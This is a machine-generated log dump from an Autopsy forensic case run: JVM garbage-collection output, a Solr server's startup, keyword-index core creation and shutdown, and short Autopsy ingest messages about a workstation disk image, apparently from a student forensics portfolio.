[2026-12-04T16:28:56.103+0000][3.743s] GC(6) Concurrent Rebuild Remembered Sets 10.789ms
[2026-12-04T16:28:56.104+0000][3.744s] GC(6) Pause Cleanup
[2026-12-04T16:28:56.104+0000][3.744s] GC(6) Pause Cleanup 31M->31M(97M) 0.074ms
[2026-12-04T16:28:56.104+0000][3.744s] GC(6) User=0.00s Sys=0.00s Real=0.00s
[2026-12-04T16:28:56.104+0000][3.744s] GC(6) Concurrent Cleanup for Next Mark
[2026-12-04T16:28:56.104+0000][3.744s] GC(6) Concurrent Cleanup for Next Mark 0.191ms
[2026-12-04T16:28:56.104+0000][3.744s] GC(6) Concurrent Mark Cycle 39.153ms
[2026-12-04T16:28:59.355+0000][6.995s] GC(7) Pause Young (Normal) (G1 Evacuation Pause)
[2026-12-04T16:28:59.355+0000][6.995s] GC(7) Using 4 workers of 4 for evacuation
[2026-12-04T16:28:59.365+0000][7.005s] GC(7)   Pre Evacuate Collection Set: 0.06ms
[2026-12-04T16:28:59.365+0000][7.005s] GC(7)   Merge Heap Roots: 0.08ms
[2026-12-04T16:28:59.365+0000][7.005s] GC(7)   Evacuate Collection Set: 8.75ms
[2026-12-04T16:28:59.365+0000][7.005s] GC(7)   Post Evacuate Collection Set: 0.56ms
[2026-12-04T16:28:59.365+0000][7.005s] GC(7)   Other: 0.10ms
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) Eden regions: 39->0(38)
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) Survivor regions: 5->4(6)
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) Old regions: 20->24
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) Archive regions: 2->2
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) Humongous regions: 4->4
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) Metaspace: 38636K(38912K)->38636K(38912K) NonClass: 34019K(34176K)->34019K(34176K) Class: 4616K(4736K)->4616K(4736K)
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) Pause Young (Normal) (G1 Evacuation Pause) 67M->31M(97M) 9.607ms
[2026-12-04T16:28:59.365+0000][7.005s] GC(7) User=0.01s Sys=0.00s Real=0.01s
[2026-12-04T16:28:59.727+0000][7.367s] GC(8) Pause Young (Normal) (G1 Evacuation Pause)
[2026-12-04T16:28:59.727+0000][7.367s] GC(8) Using 4 workers of 4 for evacuation
[2026-12-04T16:28:59.734+0000][7.374s] GC(8)   Pre Evacuate Collection Set: 0.06ms
[2026-12-04T16:28:59.734+0000][7.374s] GC(8)   Merge Heap Roots: 0.04ms
[2026-12-04T16:28:59.734+0000][7.374s] GC(8)   Evacuate Collection Set: 6.49ms
[2026-12-04T16:28:59.734+0000][7.374s] GC(8)   Post Evacuate Collection Set: 0.44ms
[2026-12-04T16:28:59.734+0000][7.374s] GC(8)   Other: 0.12ms
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) Eden regions: 38->0(36)
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) Survivor regions: 4->6(6)
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) Old regions: 24->24
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) Archive regions: 2->2
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) Humongous regions: 4->4
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) Metaspace: 44134K(44480K)->44134K(44480K) NonClass: 38769K(38976K)->38769K(38976K) Class: 5365K(5504K)->5365K(5504K)
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) Pause Young (Normal) (G1 Evacuation Pause) 69M->34M(97M) 7.212ms
[2026-12-04T16:28:59.734+0000][7.374s] GC(8) User=0.02s Sys=0.00s Real=0.01s
[2026-12-04T16:29:03.819+0000][11.459s] Heap
[2026-12-04T16:29:03.819+0000][11.459s]  garbage-first heap   total 99328K, used 51347K [0x0000000080000000, 0x0000000100000000)
[2026-12-04T16:29:03.819+0000][11.459s]   region size 1024K, 19 young (19456K), 6 survivors (6144K)
[2026-12-04T16:29:03.819+0000][11.459s]  Metaspace       used 45927K, committed 46272K, reserved 1114112K
[2026-12-04T16:29:03.819+0000][11.459s]   class space    used 5597K, committed 5760K, reserved 1048576K
===== /opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr.log =====
2026-12-04 16:28:53.590 INFO  (main) [   ] o.e.j.u.log Logging initialized @1228ms to org.eclipse.jetty.util.log.Slf4jLog
2026-12-04 16:28:53.870 INFO  (main) [   ] o.e.j.s.Server jetty-9.4.44.v20210927; built: 2021-09-27T23:02:44.612Z; git: 8da83308eeca865e495e53ef315a249d63ba9332; jvm 17.0.21.1+2-1-24.04.1-Ubuntu
2026-12-04 16:28:53.913 INFO  (main) [   ] o.e.j.d.p.ScanningAppProvider Deployment monitor [file:///opt/autopsy/autopsy-4.23.1/autopsy/solr/server/contexts/] at interval 0
2026-12-04 16:28:54.290 INFO  (main) [   ] o.e.j.w.StandardDescriptorProcessor NO JSP Support for /solr, did not find org.apache.jasper.servlet.JspServlet
2026-12-04 16:28:54.308 INFO  (main) [   ] o.e.j.s.session DefaultSessionIdManager workerName=node0
2026-12-04 16:28:54.308 INFO  (main) [   ] o.e.j.s.session No SessionScavenger set, using defaults
2026-12-04 16:28:54.313 INFO  (main) [   ] o.e.j.s.session node0 Scavenging every 660000ms
2026-12-04 16:28:54.452 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter Using logger factory org.apache.logging.slf4j.Log4jLoggerFactory
2026-12-04 16:28:54.457 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter  ___      _       Welcome to Apache Solr™ version 8.11.1
2026-12-04 16:28:54.457 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter / __| ___| |_ _   Starting in standalone mode on port 23232
2026-12-04 16:28:54.458 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter \__ \/ _ \ | '_|  Install dir: /opt/autopsy/autopsy-4.23.1/autopsy/solr
2026-12-04 16:28:54.458 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter |___/\___/_|_|    Start time: 2026-12-04T16:28:54.458917831Z
2026-12-04 16:28:54.479 INFO  (main) [   ] o.a.s.c.SolrPaths Using system property solr.solr.home: /home/runner/.autopsy/cps6004/solr
2026-12-04 16:28:54.480 INFO  (main) [   ] o.a.s.c.SolrXmlConfig Loading container configuration from /home/runner/.autopsy/cps6004/solr/solr.xml
2026-12-04 16:28:54.569 INFO  (main) [   ] o.a.s.c.SolrXmlConfig MBean server found: com.sun.jmx.mbeanserver.JmxMBeanServer@2e8c1c9b, but no JMX reporters were configured - adding default JMX reporter.
2026-12-04 16:28:55.287 INFO  (main) [   ] o.a.s.c.CoreContainer Allowing use of paths: [_ALL_]
2026-12-04 16:28:55.371 INFO  (main) [   ] o.a.s.h.c.HttpShardHandlerFactory Host whitelist initialized: WhitelistHostChecker [whitelistHosts=null, whitelistHostCheckingEnabled=true]
2026-12-04 16:28:55.639 WARN  (main) [   ] o.e.j.u.s.S.config Trusting all certificates configured for Client@5c60b0a0[provider=null,keyStore=null,trustStore=null]
2026-12-04 16:28:55.639 WARN  (main) [   ] o.e.j.u.s.S.config No Client EndPointIdentificationAlgorithm configured for Client@5c60b0a0[provider=null,keyStore=null,trustStore=null]
2026-12-04 16:28:55.877 WARN  (main) [   ] o.e.j.u.s.S.config Trusting all certificates configured for Client@1fac1d5c[provider=null,keyStore=null,trustStore=null]
2026-12-04 16:28:55.877 WARN  (main) [   ] o.e.j.u.s.S.config No Client EndPointIdentificationAlgorithm configured for Client@1fac1d5c[provider=null,keyStore=null,trustStore=null]
2026-12-04 16:28:55.921 WARN  (main) [   ] o.a.s.c.CoreContainer Not all security plugins configured!  authentication=disabled authorization=disabled.  Solr is only as secure as you make it. Consider configuring authentication/authorization before exposing Solr to users internal or external.  See https://s.apache.org/solrsecurity for more info
2026-12-04 16:28:56.067 INFO  (main) [   ] o.a.s.c.TransientSolrCoreCacheDefault Allocating transient core cache for max 2147483647 cores with initial capacity of 1024
2026-12-04 16:28:56.075 INFO  (main) [   ] o.a.s.h.a.MetricsHistoryHandler No .system collection, keeping metrics history in memory.
2026-12-04 16:28:56.131 INFO  (main) [   ] o.a.s.m.r.SolrJmxReporter JMX monitoring for 'solr.node' (registry 'solr.node') enabled at server: com.sun.jmx.mbeanserver.JmxMBeanServer@2e8c1c9b
2026-12-04 16:28:56.133 INFO  (main) [   ] o.a.s.m.r.SolrJmxReporter JMX monitoring for 'solr.jvm' (registry 'solr.jvm') enabled at server: com.sun.jmx.mbeanserver.JmxMBeanServer@2e8c1c9b
2026-12-04 16:28:56.143 INFO  (main) [   ] o.a.s.m.r.SolrJmxReporter JMX monitoring for 'solr.jetty' (registry 'solr.jetty') enabled at server: com.sun.jmx.mbeanserver.JmxMBeanServer@2e8c1c9b
2026-12-04 16:28:56.174 INFO  (main) [   ] o.a.s.c.CorePropertiesLocator Found 0 core definitions underneath /home/runner/.autopsy/cps6004/solr
2026-12-04 16:28:56.219 INFO  (main) [   ] o.e.j.s.h.ContextHandler Started o.e.j.w.WebAppContext@619bfe29{/solr,file:///opt/autopsy/autopsy-4.23.1/autopsy/solr/server/solr-webapp/webapp/,AVAILABLE}{/opt/autopsy/autopsy-4.23.1/autopsy/solr/server/solr-webapp/webapp}
2026-12-04 16:28:56.225 INFO  (main) [   ] o.e.j.s.AbstractConnector Started ServerConnector@758705fa{HTTP/1.1, (http/1.1, h2c)}{0.0.0.0:23232}
2026-12-04 16:28:56.225 INFO  (main) [   ] o.e.j.s.Server Started @3865ms
2026-12-04 16:28:57.424 INFO  (qtp1333041165-22) [   ] o.a.s.s.HttpSolrCall [admin] webapp=null path=/admin/cores params={action=STATUS&indexInfo=true&wt=javabin&version=2} status=0 QTime=12
2026-12-04 16:28:59.005 INFO  (qtp1333041165-18) [   ] o.a.s.s.HttpSolrCall [admin] webapp=null path=/admin/cores params={action=STATUS&indexInfo=true&wt=javabin&version=2} status=0 QTime=0
2026-12-04 16:28:59.010 INFO  (qtp1333041165-21) [   ] o.a.s.s.HttpSolrCall [admin] webapp=null path=/admin/cores params={action=STATUS&indexInfo=true&wt=javabin&version=2} status=0 QTime=0
2026-12-04 16:28:59.015 INFO  (qtp1333041165-21) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.s.HttpSolrCall [admin] webapp=null path=/admin/cores params={core=stmarys_inc_2026_441_20261204_043653_20261204_043654&action=STATUS&indexInfo=true&wt=javabin&version=2} status=0 QTime=0
2026-12-04 16:28:59.021 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.h.a.CoreAdminOperation core create command loadOnStartup=false&transient=true&dataDir=/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/ModuleOutput/keywordsearch/data/solr8_schema2.3&name=stmarys_inc_2026_441_20261204_043653_20261204_043654&action=CREATE&configSet=AutopsyConfig&wt=javabin&version=2
2026-12-04 16:28:59.064 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/extraction/lib filtered by .*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/extraction/lib
2026-12-04 16:28:59.064 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist filtered by apache-solr-cell-\d.*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist
2026-12-04 16:28:59.064 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/clustering/lib filtered by .*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/clustering/lib
2026-12-04 16:28:59.065 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist filtered by apache-solr-clustering-\d.*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist
2026-12-04 16:28:59.065 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/langid/lib filtered by .*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/langid/lib
2026-12-04 16:28:59.065 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist filtered by apache-solr-langid-\d.*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist
2026-12-04 16:28:59.065 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/velocity/lib filtered by .*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../contrib/velocity/lib
2026-12-04 16:28:59.065 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist filtered by apache-solr-velocity-\d.*\.jar to classpath: java.nio.file.NoSuchFileException: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/../../../dist
2026-12-04 16:28:59.065 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Couldn't add files from /total/crap/dir/ignored filtered by null to classpath: java.nio.file.NoSuchFileException: /total/crap/dir/ignored
2026-12-04 16:28:59.066 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig Using Lucene MatchVersion: 8.6.3
2026-12-04 16:28:59.092 WARN  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrConfig solrconfig.xml: <jmx> is no longer supported, use solr.xml:/metrics/reporter section instead
2026-12-04 16:28:59.103 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.s.ManagedIndexSchemaFactory The schema is configured as managed, but managed schema resource managed-schema  not found - loading non-managed schema schema.xml instead
2026-12-04 16:28:59.123 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.s.IndexSchema Schema name=Autopsy Keyword Search
2026-12-04 16:28:59.316 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.s.IndexSchema Loaded schema Autopsy Keyword Search/2.3 with uniqueid field id
2026-12-04 16:28:59.336 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.s.ManagedIndexSchema Upgraded to managed schema at /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/conf/managed-schema
2026-12-04 16:28:59.339 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.s.ManagedIndexSchemaFactory After upgrading to managed schema, renamed the non-managed schema /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/conf/schema.xml to /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/conf/schema.xml.bak
2026-12-04 16:28:59.339 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.CoreContainer Creating SolrCore 'stmarys_inc_2026_441_20261204_043653_20261204_043654' using configuration from configset /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig, trusted=true
2026-12-04 16:28:59.346 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.m.r.SolrJmxReporter JMX monitoring for 'solr.core.stmarys_inc_2026_441_20261204_043653_20261204_043654' (registry 'solr.core.stmarys_inc_2026_441_20261204_043653_20261204_043654') enabled at server: com.sun.jmx.mbeanserver.JmxMBeanServer@2e8c1c9b
2026-12-04 16:28:59.354 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrCore [[stmarys_inc_2026_441_20261204_043653_20261204_043654] ] Opening new SolrCore at [/home/runner/.autopsy/cps6004/solr/stmarys_inc_2026_441_20261204_043653_20261204_043654], dataDir=[/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/ModuleOutput/keywordsearch/data/solr8_schema2.3/]
2026-12-04 16:28:59.419 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.r.XSLTResponseWriter xsltCacheLifetimeSeconds=5
2026-12-04 16:28:59.674 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.u.UpdateHandler Using UpdateLog implementation: org.apache.solr.update.UpdateLog
2026-12-04 16:28:59.674 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.u.UpdateLog Initializing UpdateLog: dataDir= defaultSyncLevel=FLUSH numRecordsToKeep=100 maxNumLogsToKeep=10 numVersionBuckets=65536
2026-12-04 16:28:59.682 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.u.CommitTracker Hard AutoCommit: if uncommitted for 300000ms; 
2026-12-04 16:28:59.682 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.u.CommitTracker Soft AutoCommit: disabled
2026-12-04 16:28:59.745 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.r.ManagedResourceStorage File-based storage initialized to use dir: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/conf
2026-12-04 16:28:59.753 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.h.c.SpellCheckComponent Initializing spell checkers
2026-12-04 16:28:59.758 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.s.DirectSolrSpellChecker init: {name=default,field=name,classname=solr.DirectSolrSpellChecker,distanceMeasure=internal,accuracy=0.5,maxQueryFrequency=0.01,maxEdits=2,minPrefix=1,maxInspections=5,minQueryLength=4}
2026-12-04 16:28:59.763 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.h.c.QueryElevationComponent Loading QueryElevation from: /home/runner/.autopsy/cps6004/solr/configsets/AutopsyConfig/conf/elevate.xml
2026-12-04 16:28:59.776 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.h.ReplicationHandler Commits will be reserved for 10000 ms
2026-12-04 16:28:59.778 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.u.UpdateLog Could not find max version in index or recent updates, using new clock 1883663750689456128
2026-12-04 16:28:59.788 INFO  (qtp1333041165-23) [   ] o.a.s.s.HttpSolrCall [admin] webapp=null path=/admin/cores params={loadOnStartup=false&transient=true&dataDir=/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/ModuleOutput/keywordsearch/data/solr8_schema2.3&name=stmarys_inc_2026_441_20261204_043653_20261204_043654&action=CREATE&configSet=AutopsyConfig&wt=javabin&version=2} status=0 QTime=767
2026-12-04 16:28:59.817 INFO  (searcherExecutor-15-thread-1-processing-x:stmarys_inc_2026_441_20261204_043653_20261204_043654) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.S.Request [stmarys_inc_2026_441_20261204_043653_20261204_043654]  webapp=null path=null params={q=static+firstSearcher+warming+in+solrconfig.xml&distrib=false&event=firstSearcher} hits=0 status=0 QTime=35
2026-12-04 16:28:59.818 INFO  (searcherExecutor-15-thread-1-processing-x:stmarys_inc_2026_441_20261204_043653_20261204_043654) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.QuerySenderListener QuerySenderListener done.
2026-12-04 16:28:59.818 INFO  (searcherExecutor-15-thread-1-processing-x:stmarys_inc_2026_441_20261204_043653_20261204_043654) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.h.c.SpellCheckComponent Loading spell index for spellchecker: default
2026-12-04 16:28:59.818 INFO  (searcherExecutor-15-thread-1-processing-x:stmarys_inc_2026_441_20261204_043653_20261204_043654) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.h.c.SpellCheckComponent Loading spell index for spellchecker: wordbreak
2026-12-04 16:28:59.822 INFO  (searcherExecutor-15-thread-1-processing-x:stmarys_inc_2026_441_20261204_043653_20261204_043654) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.SolrCore [stmarys_inc_2026_441_20261204_043653_20261204_043654]  Registered new searcher autowarm time: 0 ms
2026-12-04 16:28:59.826 INFO  (qtp1333041165-21) [   ] o.a.s.s.HttpSolrCall [admin] webapp=null path=/admin/cores params={core=stmarys_inc_2026_441_20261204_043653_20261204_043654&action=STATUS&indexInfo=true&wt=javabin&version=2} status=0 QTime=30
2026-12-04 16:28:59.868 INFO  (qtp1333041165-17) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.S.Request [stmarys_inc_2026_441_20261204_043653_20261204_043654]  webapp=/solr path=/select params={q=*:*&rows=0&wt=javabin&version=2} hits=0 status=0 QTime=5
2026-12-04 16:28:59.920 INFO  (qtp1333041165-21) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.c.S.Request [stmarys_inc_2026_441_20261204_043653_20261204_043654]  webapp=/solr path=/select params={q=id:*_*&rows=0&wt=javabin&version=2} hits=0 status=0 QTime=35
2026-12-04 16:29:03.331 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.m.SolrMetricManager Closing metric reporters for registry=solr.core.stmarys_inc_2026_441_20261204_043653_20261204_043654 tag=null
2026-12-04 16:29:03.332 INFO  (qtp1333041165-23) [   x:stmarys_inc_2026_441_20261204_043653_20261204_043654] o.a.s.m.r.SolrJmxReporter Closing reporter [org.apache.solr.metrics.reporters.SolrJmxReporter@2ae37cba: rootName = null, domain = solr.core.stmarys_inc_2026_441_20261204_043653_20261204_043654, service url = null, agent id = null] for registry solr.core.stmarys_inc_2026_441_20261204_043653_20261204_043654/com.codahale.metrics.MetricRegistry@11211c76
2026-12-04 16:29:03.347 INFO  (qtp1333041165-23) [   ] o.a.s.c.SolrCore [stmarys_inc_2026_441_20261204_043653_20261204_043654]  CLOSING SolrCore org.apache.solr.core.SolrCore@3af0274e
2026-12-04 16:29:03.347 INFO  (qtp1333041165-23) [   ] o.a.s.m.SolrMetricManager Closing metric reporters for registry=solr.core.stmarys_inc_2026_441_20261204_043653_20261204_043654 tag=SolrCore@3af0274e
2026-12-04 16:29:03.348 INFO  (qtp1333041165-23) [   ] o.a.s.u.DirectUpdateHandler2 Committing on IndexWriter.close()  ... SKIPPED (unnecessary).
2026-12-04 16:29:03.356 INFO  (qtp1333041165-23) [   ] o.a.s.s.HttpSolrCall [admin] webapp=null path=/admin/cores params={deleteInstanceDir=false&core=stmarys_inc_2026_441_20261204_043653_20261204_043654&deleteDataDir=false&action=UNLOAD&indexInfo=true&wt=javabin&version=2&deleteIndex=false} status=0 QTime=26
2026-12-04 16:29:03.764 INFO  (ShutdownMonitor) [   ] o.e.j.s.AbstractConnector Stopped ServerConnector@758705fa{HTTP/1.1, (http/1.1, h2c)}{0.0.0.0:23232}
2026-12-04 16:29:03.764 INFO  (ShutdownMonitor) [   ] o.e.j.s.session node0 Stopped scavenging
2026-12-04 16:29:03.766 INFO  (ShutdownMonitor) [   ] o.a.s.c.CoreContainer Shutting down CoreContainer instance=806738808
2026-12-04 16:29:03.773 INFO  (ShutdownMonitor) [   ] o.a.s.m.SolrMetricManager Closing metric reporters for registry=solr.node tag=null
2026-12-04 16:29:03.773 INFO  (ShutdownMonitor) [   ] o.a.s.m.r.SolrJmxReporter Closing reporter [org.apache.solr.metrics.reporters.SolrJmxReporter@4b0b64cc: rootName = null, domain = solr.node, service url = null, agent id = null] for registry solr.node/com.codahale.metrics.MetricRegistry@7ca3a028
2026-12-04 16:29:03.775 INFO  (ShutdownMonitor) [   ] o.a.s.m.SolrMetricManager Closing metric reporters for registry=solr.jvm tag=null
2026-12-04 16:29:03.775 INFO  (ShutdownMonitor) [   ] o.a.s.m.r.SolrJmxReporter Closing reporter [org.apache.solr.metrics.reporters.SolrJmxReporter@3c79088e: rootName = null, domain = solr.jvm, service url = null, agent id = null] for registry solr.jvm/com.codahale.metrics.MetricRegistry@572e859b
2026-12-04 16:29:03.782 INFO  (ShutdownMonitor) [   ] o.a.s.m.SolrMetricManager Closing metric reporters for registry=solr.jetty tag=null
2026-12-04 16:29:03.782 INFO  (ShutdownMonitor) [   ] o.a.s.m.r.SolrJmxReporter Closing reporter [org.apache.solr.metrics.reporters.SolrJmxReporter@4a37191a: rootName = null, domain = solr.jetty, service url = null, agent id = null] for registry solr.jetty/com.codahale.metrics.MetricRegistry@84f2b10
2026-12-04 16:29:03.798 INFO  (ShutdownMonitor) [   ] o.e.j.s.h.ContextHandler Stopped o.e.j.w.WebAppContext@619bfe29{/solr,null,STOPPED}{/opt/autopsy/autopsy-4.23.1/autopsy/solr/server/solr-webapp/webapp}
===== /opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr_slow_requests.log =====

===== Autopsy case logs =====
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.0
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.1
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.2
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.3
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.4
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.5
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.6
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.7
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.8
/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.9
===== /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.0 =====
===== /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.1 =====
===== /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.2 =====
WARNING: Microsoft Edge files found, unable to parse on Non-Windows system
SEVERE: Error parsing prefetch files
WARNING: Thumbcache only Supported on Windows Platform.
INFO: Finished all ingest tasks for tier 0 of ingest job (data source = Task3_Workstation_Image.dd, data source object ID = 1, job ID = 0)
INFO: Finished all ingest tasks for tier 1 of ingest job (data source = Task3_Workstation_Image.dd, data source object ID = 1, job ID = 0)
INFO: Finished all ingest tasks for ingest job (data source = Task3_Workstation_Image.dd, data source object ID = 1, job ID = 0)
INFO: Ingest job 0 completed at 1796396237004
===== /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.3 =====
===== /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/Log/autopsy.log.4 =====
